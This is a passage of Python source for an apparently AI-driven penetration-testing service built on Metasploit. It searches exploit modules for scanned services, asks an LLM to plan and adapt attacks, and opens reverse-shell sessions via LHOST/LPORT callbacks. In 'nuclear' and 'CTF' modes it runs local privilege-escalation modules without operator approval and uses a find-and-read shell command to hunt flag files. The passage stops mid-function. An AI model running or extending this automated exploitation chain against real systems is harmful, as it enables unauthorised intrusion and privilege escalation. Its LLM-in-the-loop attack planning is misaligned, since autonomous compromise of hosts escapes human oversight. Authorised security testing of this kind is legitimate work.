            "status": "collected" if output.strip() else "no_output",
            "session_id": sid,
            "target_host": info.get("target_host", ""),
            "identity": identity,
            "uid": uid,
            "is_root": uid == 0 if uid is not None else False,
            "kernel_release": kernel,
            "os_name": os_name,
            "output": output,
        }

    FLAG_HUNT_COMMAND = (
        "for f in $(find / -xdev -maxdepth 6 -type f "
        "\\( -iname 'flag' -o -iname 'flag.txt' -o -iname 'flag_*.txt' "
        "-o -iname '*.flag' -o -iname 'secret.txt' \\) 2>/dev/null "
        "| grep -vE '^/(proc|sys|dev)' | head -15); do "
        "echo \"__DAWN_FLAG_FILE__ $f\"; head -c 1024 \"$f\" 2>/dev/null; echo; done; "
        "printf '\\n__DAWN_FLAG_END__\\n'"
    )

    def capture_flags(self, session_id: str, host: str = "") -> List[Dict[str, Any]]:
        """Read-only, bounded CTF flag hunt inside an active shell session.

        Finds a small set of common flag files under the session's own
        filesystem and reads at most 1 KiB from each. Nothing is modified.
        """
        client = self._get_client()
        sid = str(session_id)
        info = (client.sessions.list or {}).get(sid)
        if not isinstance(info, dict):
            return []
        if str(info.get("type", "")).lower() != "shell":
            return []
        marker = "__DAWN_FLAG_END__"
        try:
            shell = client.sessions.session(sid)
            shell.write(self.FLAG_HUNT_COMMAND)
            chunks = []
            deadline = time.monotonic() + 20
            while time.monotonic() < deadline:
                chunk = shell.read()
                if chunk:
                    chunks.append(str(chunk))
                    if marker in "".join(chunks):
                        break
                time.sleep(0.3)
            output = "".join(chunks).replace(marker, "")
            flags: List[Dict[str, Any]] = []
            for block in output.split("__DAWN_FLAG_FILE__")[1:]:
                first_line, _, body = block.partition("\n")
                path = first_line.strip()
                if not path:
                    continue
                flags.append({
                    "path": path[:400],
                    "content": body.strip()[:1024],
                    "session_id": sid,
                    "host": host or str(info.get("target_host", "")),
                    "captured_at": time.time(),
                })
            return flags
        except Exception as e:
            logger.error(f"Flag hunt failed on session {sid}: {e}")
            return []

    def close_session(self, session_id: str) -> bool:
        """Close an active session."""
        client = self._get_client()
        try:
            # pymetasploit3's Session.stop() wrapper raises a spurious
            # "Session ID does not exist" even when session.list shows the
            # session; the raw RPC call succeeds.
            result = client.call("session.stop", [str(session_id)])
            if isinstance(result, dict):
                return str(result.get("result", "")).lower() == "success"
            return bool(result)
        except Exception as e:
            logger.error(f"Failed to close session {session_id}: {e}")
            return False

    def auto_exploit(
        self,
        findings: List[Dict[str, Any]],
        target_ip: str,
        lhost: str = "0.0.0.0",
        lport: int = 4444,
        progress_callback=None,
    ) -> List[Dict[str, Any]]:
        """Automatically search and run exploits for all findings.

        Returns list of exploit results.
        """
        results = []

        for finding in findings:
            service = finding.get("service", "unknown")
            port = finding.get("port", 0)
            product = finding.get("product", "")
            version = finding.get("version", "")

            if progress_callback:
                progress_callback(f"Searching exploits for {service} on port {port}...")

            exploits = self.search_exploits(service, product, version)
            if progress_callback:
                progress_callback(f"Found {len(exploits)} potential exploit(s) for port {port}/{service}")

            for exploit_info in exploits[:5]:  # Limit to top 5 per service
                module = exploit_info["module"]
                if progress_callback:
                    progress_callback(f"Running {module} against {target_ip}:{port}...")

                result = self.run_exploit(
                    module_name=module,
                    target_ip=target_ip,
                    target_port=port,
                    payload_type="auto",
                    lhost=lhost,
                    lport=lport,
                )
                result["exploit_info"] = exploit_info
                results.append(result)

                if result["status"] == "success":
                    if progress_callback:
                        progress_callback(f"SUCCESS: Session opened via {module}!")
                    break  # Got a session, move to next port

        return results

    def search_all_modules(self, query: str = "") -> List[str]:
        """Search all available exploit modules."""
        client = self._get_client()
        try:
            results = client.modules.search(f"type:exploit {query}")
            return [m.get("fullname", m.get("name", "")) for m in results if m.get("fullname")]
        except Exception as e:
            logger.warning(f"Module search failed: {e}")
            return []

    @staticmethod
    def normalize_cve_id(value: str) -> Optional[str]:
        parts = str(value or "").strip().upper().split("-")
        if (len(parts) == 3 and parts[0] == "CVE" and len(parts[1]) == 4
                and parts[1].isdigit() and parts[2].isdigit()):
            return "-".join(parts)
        return None

    def search_cve_modules(self, cve_id: str) -> List[str]:
        """Return only Metasploit modules indexed against an exact CVE ID."""
        normalized = self.normalize_cve_id(cve_id)
        if not normalized:
            return []
        cache = getattr(self, "_cve_module_cache", None)
        if cache is None:
            cache = self._cve_module_cache = {}
        if normalized not in cache:
            cache[normalized] = sorted(set(
                self.search_all_modules(f"cve:{normalized[4:]}")
            ))
        return cache[normalized]

    @staticmethod
    def match_cve_modules(finding: Dict[str, Any], service_modules: List[Dict[str, Any]],
                          modules_by_cve: Dict[str, List[str]]) -> List[Dict[str, Any]]:
        """Separate exact CVE references from service-search compatibility evidence."""
        matched = []
        live_cves = finding.get("live_cves", []) or []
        service_names = {item.get("module") for item in service_modules if item.get("module")}
        for cve in live_cves:
            if not isinstance(cve, dict):
                continue
            cve_id = MetasploitService.normalize_cve_id(cve.get("id", ""))
            if not cve_id:
                continue
            references = list(modules_by_cve.get(cve_id, []))
            candidates = [module for module in references if module in service_names]
            if candidates:
                status = "exact_reference_and_service_candidate"
            elif references:
                status = "reference_without_service_candidate"
            else:
                status = "no_reference_module_found"
            matched.append({
                "finding": {
                    "host": finding.get("host", ""),
                    "port": finding.get("port"),
                    "service": finding.get("service", ""),
                    "product": finding.get("product", ""),
                    "version": finding.get("version", ""),
                },
                "cve_id": cve_id,
                "cvss": cve.get("score"),
                "severity": cve.get("severity", "unknown"),
                "kev": bool(cve.get("kev")),
                "reference_modules": references[:12],
                "matched_modules": candidates,
                "attempted_modules": [],
                "status": status,
            })
        return matched

    def module_exists(self, module_name: str) -> bool:
        """Check whether an exploit module actually exists (with caching)."""
        if not hasattr(self, "_module_cache"):
            self._module_cache = {}
        cache = self._module_cache
        if module_name in cache:
            return cache[module_name]

        client = self._get_client()
        exists = False
        try:
            # modules.use returns False (bool) when the module cannot be loaded
            mod = client.modules.use("exploit", module_name)
            exists = not isinstance(mod, bool) and mod is not None
        except Exception:
            exists = False
        cache[module_name] = exists
        return exists

    def llm_driven_exploit(
        self,
        findings: List[Dict[str, Any]],
        target_ip: str,
        ai_analyzer,
        lhost: str = "0.0.0.0",
        lport: int = 4444,
        max_iterations: int = 3,
        progress_callback=None,
        playbook_store=None,
        max_playbook_attempts: int = 2,
        post_exploit: bool = True,
        cve_service=None,
        nuclear_mode: bool = False,
        ctf_mode: bool = False,
    ) -> Dict[str, Any]:
        """Playbook-first, LLM-assisted adaptive exploitation loop.

        Phase 0: Try learned playbooks (no LLM) - fast path for known targets
        Phase 1: LLM plans exploits for remaining/novel services
        Phase 2: Execute the plan and record outcomes
        Phase 3: LLM adapts strategy on failures
        Phase 4: Promote successes into learned playbooks + final analysis
        """
        all_results = []
        all_sessions = []
        exploited_ports = set()
        attempted = set()
        exploit_chain = []
        cve_modules_by_id = {}
        service_candidates_by_finding = {}
        nuclear_remote_attempts = {}
        nuclear_remote_limit = 8
        # CTF mode is the "do whatever it takes" budget: every credible module,
        # wider per-host attempt cap, and a slightly larger local escalation
        # budget. Both aggressive paths remain scope- and phrase-gated upstream.
        aggressive_mode = bool(nuclear_mode or ctf_mode)
        remote_attempt_cap = 10 if ctf_mode else nuclear_remote_limit
        lpe_attempts_per_session = 3 if ctf_mode else 2
        ctf_flags = []

        def finding_key(finding):
            return (
                str(finding.get("host", target_ip)),
                str(finding.get("port", "")),
                str(finding.get("service", "")).lower(),
                str(finding.get("product", "")).lower(),
                str(finding.get("version", "")).lower(),
            )

        # Exact Metasploit CVE-reference lookups are scan-local and never create
        # a persisted playbook for each CVE.
        live_cve_ids = []
        for finding in findings:
            for cve in finding.get("live_cves", []) or []:
                if isinstance(cve, dict):
                    normalized = self.normalize_cve_id(cve.get("id", ""))
                    if normalized and normalized not in live_cve_ids:
                        live_cve_ids.append(normalized)
        for cve_id in live_cve_ids:
            try:
                cve_modules_by_id[cve_id] = self.search_cve_modules(cve_id)
            except Exception as e:
                cve_modules_by_id[cve_id] = []
                logger.warning("CVE module search failed for %s: %s", cve_id, e)

        # CVE-bearing findings get service-specific candidates before the
        # playbook fast path so the report can distinguish reference evidence.
        for finding in findings:
            if not finding.get("live_cves"):
                continue
            try:
                service_candidates_by_finding[finding_key(finding)] = self.search_exploits(
                    finding.get("service", ""),
                    finding.get("product", ""),
                    finding.get("version", ""),
                )
            except Exception as e:
                service_candidates_by_finding[finding_key(finding)] = []
                logger.warning("Service candidate search failed for port %s: %s", finding.get("port"), e)

        cve_module_matches = []
        for finding in findings:
            service_candidates = service_candidates_by_finding.get(finding_key(finding), [])
            cve_module_matches.extend(
                self.match_cve_modules(finding, service_candidates, cve_modules_by_id)
            )

        def finding_for_port(p, host=None):
            for f in findings:
                if str(f.get("port")) == str(p) and (
                    host is None or str(f.get("host", target_ip)) == str(host)
                ):
                    return f
            return {"service": "unknown", "port": p, "product": "", "version": ""}

        def target_for_finding(finding):
            host = str(finding.get("host") or "").strip()
            return host if host and host not in ("-", "unknown") else target_ip

        def finding_action_key(finding):
            return (target_for_finding(finding), str(finding.get("port", "")))

        def cve_ids_for(finding, module):
            ids = []
            for cve in finding.get("live_cves", []) or []:
                if not isinstance(cve, dict):
                    continue
                cve_id = self.normalize_cve_id(cve.get("id", ""))
                if cve_id and module in cve_modules_by_id.get(cve_id, []):
                    ids.append(cve_id)
            return ids

        def append_sessions(result, module, port, host=None):
            ids = result.get("session_ids") or ([result.get("session_id")] if result.get("session_id") else [])
            result["session_ids"] = [str(sid) for sid in ids if sid is not None]
            for sid in result["session_ids"]:
                if not any(str(session.get("session_id")) == sid for session in all_sessions):
                    session_record = {
                        "session_id": sid,
                        "session_type": result.get("session_type", "unknown"),
                        "module": module,
                        "port": port,
                        "host": host or result.get("target") or target_ip,
                        "identity_verified": "uid=" in str(result.get("session_proofs", {}).get(sid, "")).lower(),
                        "identity_evidence": result.get("session_proofs", {}).get(sid, ""),
                    }
                    if post_exploit:
                        facts = self.collect_session_facts(sid)
                        session_record["post_exploit_facts"] = facts
                        result.setdefault("post_exploit_observations", []).append(facts)
                        if facts.get("identity"):
                            result.setdefault("session_proofs", {})[sid] = facts["identity"]
                            result["session_verified"] = bool(facts.get("uid") is not None)
                            result["session_identity_verified"] = bool(facts.get("uid") is not None)
                            session_record["identity_verified"] = bool(facts.get("uid") is not None)
                            session_record["identity_evidence"] = facts["identity"]
                    all_sessions.append(session_record)
            if (exploit_chain and result.get("sequence") == exploit_chain[-1].get("sequence")
                    and result.get("post_exploit_observations")):
                exploit_chain[-1]["post_exploit_observations"] = result["post_exploit_observations"]

        def record_sequence_step(result, finding, module, phase, reasoning="", candidate_source=""):
            cve_ids = cve_ids_for(finding, module)
            session_ids = result.get("session_ids") or ([result.get("session_id")] if result.get("session_id") else [])
            step = {
                "sequence": len(exploit_chain) + 1,
                "phase": phase,
                "host": result.get("target") or target_for_finding(finding),
                "port": result.get("port", finding.get("port")),
                "module": module,
                "cve_ids": cve_ids,
                "status": result.get("status", "unknown"),
                "session_ids": [str(sid) for sid in session_ids if sid is not None],
                "reasoning": reasoning or result.get("llm_reasoning", ""),
                "evidence": result.get("output", ""),
                "preceded_by_sessions": [str(s.get("session_id")) for s in all_sessions],
                "candidate_source": candidate_source,
                "dependency_verified": False,
            }
            result["sequence"] = step["sequence"]
            result["phase"] = phase
            result["cve_ids"] = cve_ids
            result["candidate_source"] = candidate_source
            exploit_chain.append(step)
            for match in cve_module_matches:
                if match.get("cve_id") in cve_ids:
                    if (module not in match["matched_modules"]
                            and candidate_source == "learned_playbook"):
                        match["matched_modules"].append(module)
                        match["status"] = "exact_reference_and_learned_playbook"
                    if (result.get("status") != "skipped"
                            and module not in match["attempted_modules"]):
                        match["attempted_modules"].append(module)
                    if result.get("status") in ("success", "proof_obtained"):
                        match["status"] = "execution_proof_obtained"

        def record_and_promote(port, module, result, opts, host=None):
            if playbook_store is None:
                return
            f = finding_for_port(port, host)
            success = result.get("status") == "success"
            playbook_store.record_outcome(f, module, success, "auto", opts)
            if success:
                playbook_store.promote(f, module, "auto", opts, origin="llm")
                if progress_callback:
                    progress_callback(f"Learned new playbook from successful exploit: {module}")

        def run_native_proof_if_supported(finding, result):
            if result.get("status") != "no_session" or not NativeCVEProvider.supports(finding):
                return result
            proof = NativeCVEProvider.prove(
                result.get("target") or target_for_finding(finding), int(finding.get("port") or 21)
            )
            result["metasploit_output"] = result.get("output", "")
            result["native_proof"] = proof
            if proof.get("status") == "proof_obtained":
                result["status"] = "proof_obtained"
                result["execution_provider"] = proof.get("provider")
                result["output"] = proof.get("evidence", "Read-only identity proof obtained")
            return result

        # -------- Phase 0: learned playbooks (fast path, no LLM) --------
        if playbook_store is not None:
            if progress_callback:
                progress_callback("Checking learned playbooks for known fingerprints...")
            for finding in findings:
                port = finding.get("port")
                host = target_for_finding(finding)
                if finding_action_key(finding) in exploited_ports:
                    continue
                matches = playbook_store.get_candidates(finding)
                if not matches:
                    continue
                fps = playbook_store.fingerprint_key(playbook_store.fingerprint(finding))
                if progress_callback:
                    progress_callback(f"Playbook match for {fps}: {len(matches)} known technique(s)")
                attempts = 0
                for pb in matches:
                    if attempts >= max_playbook_attempts:
                        if progress_callback:
                            progress_callback(f"Reached playbook attempt cap ({max_playbook_attempts}) for port {port}")
                        break
                    module = pb.get("module")
                    if not module or not self.module_exists(module):
                        continue
                    if not self.module_matches_product(
                        module, finding.get("product", ""), finding.get("service", "")
                    ):
                        if progress_callback:
                            progress_callback(
                                f"Skipped playbook {module}: does not target detected "
                                f"product {finding.get('product') or 'unknown'}"
                            )
                        continue
                    # A playbook that names a product while the finding does not is
                    # the dangerous case: we have no evidence the product is even
                    # present. Check the module against the playbook's own product
                    # so an apache-learned technique never fires at an unidentified
                    # port.
                    pb_fp = pb.get("fingerprint") or {}
                    pb_product = str(pb_fp.get("product") or "")
                    finding_product = str(finding.get("product") or "")
                    if pb_product and not finding_product and not self.module_matches_product(
                        module, pb_product, finding.get("service", "")
                    ):
                        if progress_callback:
                            progress_callback(
                                f"Skipped playbook {module}: targets {pb_product}, but "
                                f"port {port} product is unidentified"
                            )
                        continue
                    if aggressive_mode and nuclear_remote_attempts.get(host, 0) >= remote_attempt_cap:
                        if progress_callback:
                            progress_callback(
                                f"{'CTF' if ctf_mode else 'Nuclear'} remote exploit cap ({remote_attempt_cap}) reached for {host}"
                            )
                        break
                    attempts += 1
                    if progress_callback:
                        progress_callback(
                            f"Playbook attempt: {module} on port {port} "
                            f"(score={pb.get('score')}, {pb['stats'].get('successes',0)}/{pb['stats'].get('runs',0)} wins)"
                        )
                    attempted.add((host, str(port), module))
                    if aggressive_mode:
                        nuclear_remote_attempts[host] = nuclear_remote_attempts.get(host, 0) + 1
                    result = self.run_exploit(
                        module_name=module,
                        target_ip=host,
                        target_port=port,
                        payload_type=pb.get("payload_preference", "auto"),
                        lhost=lhost,
                        lport=lport,
                        extra_options=pb.get("options", {}),
                    )
                    result = run_native_proof_if_supported(finding, result)
                    result["llm_reasoning"] = f"Learned playbook (score={pb.get('score')})"
                    result["from_playbook"] = pb.get("id")
                    all_results.append(result)
                    record_sequence_step(
                        result, finding, module, "learned_playbook",
                        result["llm_reasoning"], "learned_playbook",
                    )
                    playbook_store.record_outcome(
                        finding, module, result["status"] == "success",
                        pb.get("payload_preference", "auto"), pb.get("options", {})
                    )
                    if result["status"] == "success":
                        append_sessions(result, module, port, host)
                    if result["status"] in ("success", "proof_obtained"):
                        exploited_ports.add(finding_action_key(finding))
                        if progress_callback:
                            if result["status"] == "success":
                                progress_callback(f"SUCCESS via learned playbook: session {result.get('session_id')}!")
                            else:
                                progress_callback(f"Vulnerability proof obtained without a persistent session: {module}")
                        break

        # Only ask the LLM about services we haven't already compromised
        remaining_findings = [f for f in findings if finding_action_key(f) not in exploited_ports]

        if progress_callback:
            progress_callback("Querying Metasploit module database...")

        # Build a numbered list of REAL candidate modules matching each discovered service
        candidates = []
        cid = 1
        for finding in remaining_findings:
            port = finding.get("port")
            host = target_for_finding(finding)
            if finding_action_key(finding) in exploited_ports:
                continue
            service = finding.get("service", "")
            product = finding.get("product", "")
            version = finding.get("version", "")
            exploits = service_candidates_by_finding.get(finding_key(finding))
            if exploits is None:
                exploits = self.search_exploits(service, product, version)
            added = 0
            live_by_id = {
                self.normalize_cve_id(cve.get("id", "")): cve
                for cve in finding.get("live_cves", []) or []
                if isinstance(cve, dict) and self.normalize_cve_id(cve.get("id", ""))
            }
            prepared = []
            for e in exploits:
                module = e.get("module")
                if not module:
                    continue
                module_cves = [
                    cve_id for cve_id, modules in cve_modules_by_id.items()
                    if module in modules and cve_id in live_by_id
                ]
                cve_records = [live_by_id[cve_id] for cve_id in module_cves]
                cvss_scores = []
                for cve in cve_records:
                    try:
                        cvss_scores.append(float(cve.get("score")))
                    except (TypeError, ValueError):
                        continue
                prepared.append({
                    "module": module,
                    "host": host,
                    "service": service,
                    "port": port,
                    "product": product,
                    "description": e.get("description", ""),
                    "rank": e.get("rank", ""),
                    "cve_ids": module_cves,
                    "kev": any(bool(cve.get("kev")) for cve in cve_records),
                    "cvss": max(cvss_scores, default=None),
                    "candidate_source": "service_search",
                })
            rank_order = {"excellent": 0, "great": 1, "good": 2, "normal": 3, "average": 4, "low": 5}
            prepared.sort(key=lambda c: (
                0 if c["cve_ids"] else 1,
                0 if c["kev"] else 1,
                -(c["cvss"] or 0),
                rank_order.get(str(c["rank"]).lower(), 3),
            ))
            for candidate in prepared[:15]:
                candidate["id"] = cid
                candidates.append(candidate)
                cid += 1
                added += 1
            if added and progress_callback:
                progress_callback(f"Port {port} ({service}): {added} candidate module(s)")

        candidate_by_key = {
            (str(candidate.get("host", target_ip)), str(candidate.get("port")), candidate.get("module")): candidate
            for candidate in candidates
        }

        if progress_callback:
            progress_callback(f"Found {len(candidates)} real candidate module(s) across all services")

        # Phase 1: LLM plans the exploitation using ONLY numbered candidates
        if progress_callback:
            progress_callback("Asking LLM to create exploitation plan...")

        plan = ai_analyzer.plan_exploits(remaining_findings, candidates, target_ip)
        strategy = plan.get("strategy", "No strategy")
        exploit_plan = plan.get("plan", [])

        if progress_callback:
            progress_callback(f"LLM Strategy: {strategy}")
            progress_callback(f"LLM planned {len(exploit_plan)} exploit(s)")

        attempted = {
            (str(r.get("target") or target_ip), str(r.get("port")), r.get("module"))
            for r in all_results
        }

        def available_candidates():
            return [
                c for c in candidates
                if (str(c.get("host", target_ip)), str(c.get("port")), c.get("module")) not in attempted
                and (str(c.get("host", target_ip)), str(c.get("port"))) not in exploited_ports
            ]

        def validated_action(action, source):
            if not isinstance(action, dict):
                return None
            module = action.get("module")
            port = action.get("target_port")
            host = str(action.get("target_host") or "")
            candidate = candidate_by_key.get((host, str(port), module)) if host else None
            if candidate is None:
                options = [c for c in candidates if str(c.get("port")) == str(port) and c.get("module") == module]
                candidate = options[0] if len(options) == 1 else None
            if not candidate:
                return None
            host = str(candidate.get("host", target_ip))
            if (host, str(port), module) in attempted:
                return None
            if (host, str(port)) in exploited_ports:
                return None
            merged = dict(candidate)
            merged.update(action)
            merged["module"] = module
            merged["target_host"] = host
            merged["target_port"] = candidate.get("port")
            merged["candidate_source"] = source
            return merged

        def execute_action(action):
            module = action["module"]
            port = action["target_port"]
            host = str(action.get("target_host") or target_ip)
            finding = finding_for_port(port, host)
            key = (host, str(port), module)
            if key in attempted:
                return None
            if (host, str(port)) in exploited_ports:
                skipped = {
                    "port": port,
                    "module": module,
                    "status": "skipped",
                    "output": "A session or native proof was already obtained for this service; redundant remote exploit skipped.",
                    "cve_ids": action.get("cve_ids", []),
                }
                record_sequence_step(
                    skipped, finding, module, "sequence_guard", skipped["output"],
                    action.get("candidate_source", "initial_plan"),
                )
                if progress_callback:
                    progress_callback(f"Skipping redundant exploit for already verified port {port}")
                return None
            attempted.add(key)
            if aggressive_mode:
                if nuclear_remote_attempts.get(host, 0) >= remote_attempt_cap:
                    attempted.discard(key)
                    if progress_callback:
                        progress_callback(
                            f"{'CTF' if ctf_mode else 'Nuclear'} remote exploit cap ({remote_attempt_cap}) reached for {host}"
                        )
                    return None
                nuclear_remote_attempts[host] = nuclear_remote_attempts.get(host, 0) + 1
            if not self.module_exists(module):
                if progress_callback:
                    progress_callback(f"Skipping invalid module (not found): {module}")
                return None
            if not self.module_matches_product(
                module, (finding or {}).get("product", ""), (finding or {}).get("service", "")
            ):
                detected = (finding or {}).get("product") or "unknown"
                if progress_callback:
                    progress_callback(
                        f"Skipping {module}: does not target detected product {detected}"
                    )
                return None

            source = action.get("candidate_source", "llm_plan")
            reasoning = action.get("reasoning", "")
            if progress_callback:
                progress_callback(f"{source}: {module} on port {port} ({reasoning})")
            options = action.get("options", {})
            opts = dict(options) if isinstance(options, dict) else {}
            opts.pop("RHOST", None)
            opts.pop("RHOSTS", None)
            opts.pop("RPORT", None)
            opts["LHOST"] = lhost
            opts["LPORT"] = str(lport)
            result = self.run_exploit(
                module_name=module,
                target_ip=host,
                target_port=port,
                payload_type="auto",
                lhost=lhost,
                lport=lport,
                extra_options=opts,
            )
            result = run_native_proof_if_supported(finding, result)
            result["llm_reasoning"] = reasoning
            result["candidate_source"] = source
            all_results.append(result)
            record_and_promote(port, module, result, opts, host)
            record_sequence_step(result, finding, module, source, reasoning, source)
            if result.get("status") == "success":
                append_sessions(result, module, port, host)
            if result.get("status") in ("success", "proof_obtained"):
                exploited_ports.add((host, str(port)))
                if progress_callback:
                    if result["status"] == "success":
                        progress_callback(f"SUCCESS: session {result.get('session_ids', [result.get('session_id')])[0]} via {module}")
                    else:
                        progress_callback(f"PROOF: CVE behavior confirmed via {result.get('execution_provider')}")
            return result

        pending = []
        for step in exploit_plan:
            action = validated_action(step, "initial_plan")
            if action:
                pending.append(action)
        adaptation_round = 0
        adaptation_stopped = False

        def next_adaptive_action():
            nonlocal adaptation_round, adaptation_stopped
            possible = available_candidates()
            if adaptation_stopped or adaptation_round >= max_iterations or not possible:
                return None
            adaptation_round += 1
            if progress_callback:
                progress_callback(f"Adaptive replan {adaptation_round}/{max_iterations} using current outcomes and sessions...")
            adaptation = ai_analyzer.adapt_strategy(
                remaining_findings, all_results, target_ip, adaptation_round, possible
            )
            if not adaptation.get("continue", False):
                adaptation_stopped = True
                if progress_callback:
                    progress_callback(f"Adaptive planner stopped: {adaptation.get('reasoning', 'no further step')}")
                return None
            for raw_action in adaptation.get("next_actions", []):
                action = validated_action(raw_action, "adaptive_replan")
                if action:
                    return action
            if progress_callback:
                progress_callback("Adaptive planner returned no new validated candidate")
            return None

        while pending or (not adaptation_stopped and adaptation_round < max_iterations):
            if pending:
                action = pending.pop(0)
            else:
                action = next_adaptive_action()
                if action is None:
                    break

            result = execute_action(action)
            if result is None:
                continue

            # Replan after every outcome, not only after exhausting the initial plan.
            if not adaptation_stopped and adaptation_round < max_iterations:
                adaptive = next_adaptive_action()
                if adaptive:
                    pending.insert(0, adaptive)

        # Local escalation candidates are discovered from session evidence.
        # Normal mode leaves them for operator approval; nuclear/CTF modes may
        # run a small bounded set with AutoCheck after explicit upstream
        # authorization (the phrase-gated scan request).
        local_escalation_candidates = []
        post_exploit_assessment = []
        nuclear_lpe_attempts = {}
        lpe_phase = "ctf_local_privilege_escalation" if ctf_mode else "nuclear_local_privilege_escalation"
        mode_label = "CTF" if ctf_mode else "Nuclear"
        if post_exploit:
            for session in all_sessions:
                facts = session.get("post_exploit_facts", {})
                kernel = str(facts.get("kernel_release") or "").strip()
                if facts.get("is_root"):
                    post_exploit_assessment.append({
                        "session_id": session.get("session_id"),
                        "status": "already_root",
                        "os_name": facts.get("os_name", ""),
                        "kernel_release": kernel,
                        "identity": facts.get("identity", ""),
                        "note": "Root identity was already confirmed; no local privilege escalation was attempted.",
                    })
                    continue
                if not kernel:
                    post_exploit_assessment.append({
                        "session_id": session.get("session_id"),
                        "status": "insufficient_system_facts",
                        "reason": "No Linux kernel release was captured from the shell.",
                    })
                    continue
                if cve_service is None:
                    post_exploit_assessment.append({
                        "session_id": session.get("session_id"),
                        "status": "cve_provider_unavailable",
                        "kernel_release": kernel,
                    })
                    continue
                query = f"Linux kernel {kernel}"
                try:
                    cves = cve_service.search_cves(query, limit=5)
                except Exception as e:
                    cves = []
                    post_exploit_assessment.append({
                        "session_id": session.get("session_id"),
                        "status": "cve_lookup_failed",
                        "kernel_release": kernel,
                        "reason": str(e)[:250],
                    })
                candidate_count = 0
                for cve in cves:
                    cve_id = self.normalize_cve_id(cve.get("id", "")) if isinstance(cve, dict) else None
                    if not cve_id:
                        continue
                    for module in self.search_cve_modules(cve_id):
                        if "/local/" not in module:
                            continue
                        try:
                            info = self._get_client().call("module.info", ["exploit", module])
                        except Exception:
                            continue
                        options = info.get("options", {}) if isinstance(info, dict) else {}
                        if not isinstance(options, dict) or "SESSION" not in options:
                            continue
                        compatible = self._get_client().call("module.compatible_payloads", [module])
                        payloads = compatible.get("payloads", []) if isinstance(compatible, dict) else []
                        missing_options = [
                            name for name, meta in options.items()
                            if isinstance(meta, dict) and meta.get("required")
                            and name != "SESSION" and meta.get("default") in (None, "")
                            and name not in ("LHOST", "LPORT", "PAYLOAD", "TARGET", "AutoCheck", "ForceExploit")
                        ]
                        session_type = str(session.get("session_type", "unknown")).lower()
                        if not payloads:
                            continue
                        execution_ready = bool(payloads) and not missing_options and session_type in ("shell", "meterpreter")
                        local_escalation_candidates.append({
                            "host": session.get("host", target_ip),
                            "session_id": session.get("session_id"),
                            "session_type": session_type,
                            "os_name": facts.get("os_name", ""),
                            "kernel_release": kernel,
                            "cve_id": cve_id,
                            "cvss": cve.get("score"),
                            "severity": cve.get("severity", "unknown"),
                            "kev": bool(cve.get("kev")),
                            "module": module,
                            "module_rank": info.get("rank", "unknown"),
                            "compatible_payloads": payloads[:5],
                            "evidence_basis": f"NVD keyword search: {query}; exact Metasploit CVE reference",
                            "status": "candidate_only_requires_review",
                            "requires_operator_approval": not aggressive_mode,
                            "execution_ready": execution_ready,
                            "execution_reason": (
                                "Ready for a manually approved Metasploit AutoCheck"
                                if execution_ready else
                                "Source session type is not supported: " + session_type
                                if session_type not in ("shell", "meterpreter") else
                                "Required options are missing: " + ", ".join(missing_options)
                                if missing_options else
                                "No compatible payload is available"
                            ),
                            "missing_options": missing_options,
                            "module_check": "not_run; Metasploit AutoCheck remains enabled at execution",
                        })
                        candidate_count += 1
                        candidate = local_escalation_candidates[-1]
                        session_key = str(session.get("session_id"))
                        attempts_for_session = nuclear_lpe_attempts.get(session_key, 0)
                        if aggressive_mode and execution_ready and attempts_for_session < lpe_attempts_per_session:
                            nuclear_lpe_attempts[session_key] = attempts_for_session + 1
                            callback_port = allocate_lport(4444, 200)
                            try:
                                lpe_result = self.run_session_exploit(
                                    module_name=module,
                                    session_id=session_key,
                                    target_ip=str(session.get("host", target_ip)),
                                    lhost=lhost,
                                    lport=callback_port,
                                    expected_cve=cve_id,
                                )
                            finally:
                                release_lport(callback_port)
                            lpe_result.update({
                                "port": "local",
                                "phase": lpe_phase,
                                "target": str(session.get("host", target_ip)),
                                "candidate_source": (
                                    "ctf_exact_cve_session_module" if ctf_mode
                                    else "nuclear_exact_cve_session_module"
                                ),
                            })
                            all_results.append(lpe_result)
                            candidate["last_attempt_status"] = lpe_result.get("status", "unknown")
                            candidate["requires_operator_approval"] = False
                            candidate["status"] = (
                                ("ctf_attempt_" if ctf_mode else "nuclear_attempt_")
                                + str(lpe_result.get("status", "unknown"))
                            )
                            candidate["module_check"] = (
                                "AutoCheck enabled; phrase-authorized "
                                + mode_label + " attempt recorded"
                            )
                            exploit_chain.append({
                                "sequence": len(exploit_chain) + 1,
                                "phase": lpe_result["phase"],
                                "host": lpe_result["target"],
                                "port": "local",
                                "module": module,
                                "cve_ids": [cve_id],
                                "status": lpe_result.get("status", "unknown"),
                                "session_ids": lpe_result.get("session_ids", []),
                                "reasoning": (
                                    f"{mode_label} mode: exact CVE reference on observed "
                                    "kernel/session; Metasploit AutoCheck remained enabled."
                                ),
                                "evidence": lpe_result.get("evidence") or lpe_result.get("output", ""),
                                "preceded_by_sessions": [session_key],
                                "dependency_verified": True,
                            })
                            if lpe_result.get("status") == "success":
                                post_exploit_assessment.append({
                                    "session_id": session_key,
                                    "status": "privilege_escalation_verified",
                                    "cve_id": cve_id,
                                    "module": module,
                                    "evidence": lpe_result.get("evidence", ""),
                                })
                                for sid in lpe_result.get("session_ids", []):
                                    if not any(str(existing.get("session_id")) == str(sid) for existing in all_sessions):
                                        new_session = {
                                            "session_id": str(sid), "session_type": lpe_result.get("session_type", "unknown"),
                                            "host": lpe_result["target"], "module": module, "port": "local",
                                            "identity_verified": bool(lpe_result.get("privilege_escalated")),
                                            "identity_evidence": lpe_result.get("evidence", ""),
                                        }
                                        if post_exploit:
                                            new_session["post_exploit_facts"] = self.collect_session_facts(sid)
                                        all_sessions.append(new_session)
                            elif lpe_result.get("status") == "session_obtained":
                                post_exploit_assessment.append({
                                    "session_id": session_key,
                                    "status": "local_exploit_session_obtained_but_privilege_unverified",
                                    "cve_id": cve_id,
                                    "module": module,
                                })
                            if progress_callback:
                                progress_callback(
                                    f"{mode_label} local escalation {lpe_result.get('status')}: {module} on {lpe_result['target']}"
                                )
                        if len(local_escalation_candidates) >= 10:
                            break
                    if len(local_escalation_candidates) >= 10:
                        break
                post_exploit_assessment.append({
                    "session_id": session.get("session_id"),
                    "status": "candidate_search_complete",
                    "os_name": facts.get("os_name", ""),
                    "kernel_release": kernel,
                    "cve_query": query,
                    "local_candidates": candidate_count,
                    "note": (
                        f"{mode_label} mode used bounded exact-reference candidates with AutoCheck."
                        if aggressive_mode else
                        "Keyword/CVE-reference candidates are not confirmed vulnerable; no local exploit was run automatically."
                    ),
                })

        # CTF mode: keep going until the objective is met — after remote and
        # local attempts, hunt for flags inside every live session.
        if ctf_mode and all_sessions:
            if progress_callback:
